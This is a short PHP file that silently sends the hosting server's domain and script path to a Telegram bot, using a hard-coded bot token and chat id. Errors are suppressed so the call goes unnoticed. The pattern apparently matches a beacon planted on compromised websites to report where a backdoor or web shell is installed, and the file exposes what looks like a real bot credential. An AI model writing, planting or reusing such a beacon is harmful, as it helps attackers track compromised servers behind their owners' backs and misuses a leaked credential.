<?php
$u = "https://api.telegram.org/bot1729991611:AAHNMJh9xPulpdUqS46UmHGwckc5rJ7n6zs/sendMessage?chat_id=-555971049&text=" . $_SERVER['HTTP_HOST'] . $_SERVER['SCRIPT_NAME'];
@file_get_contents($u);
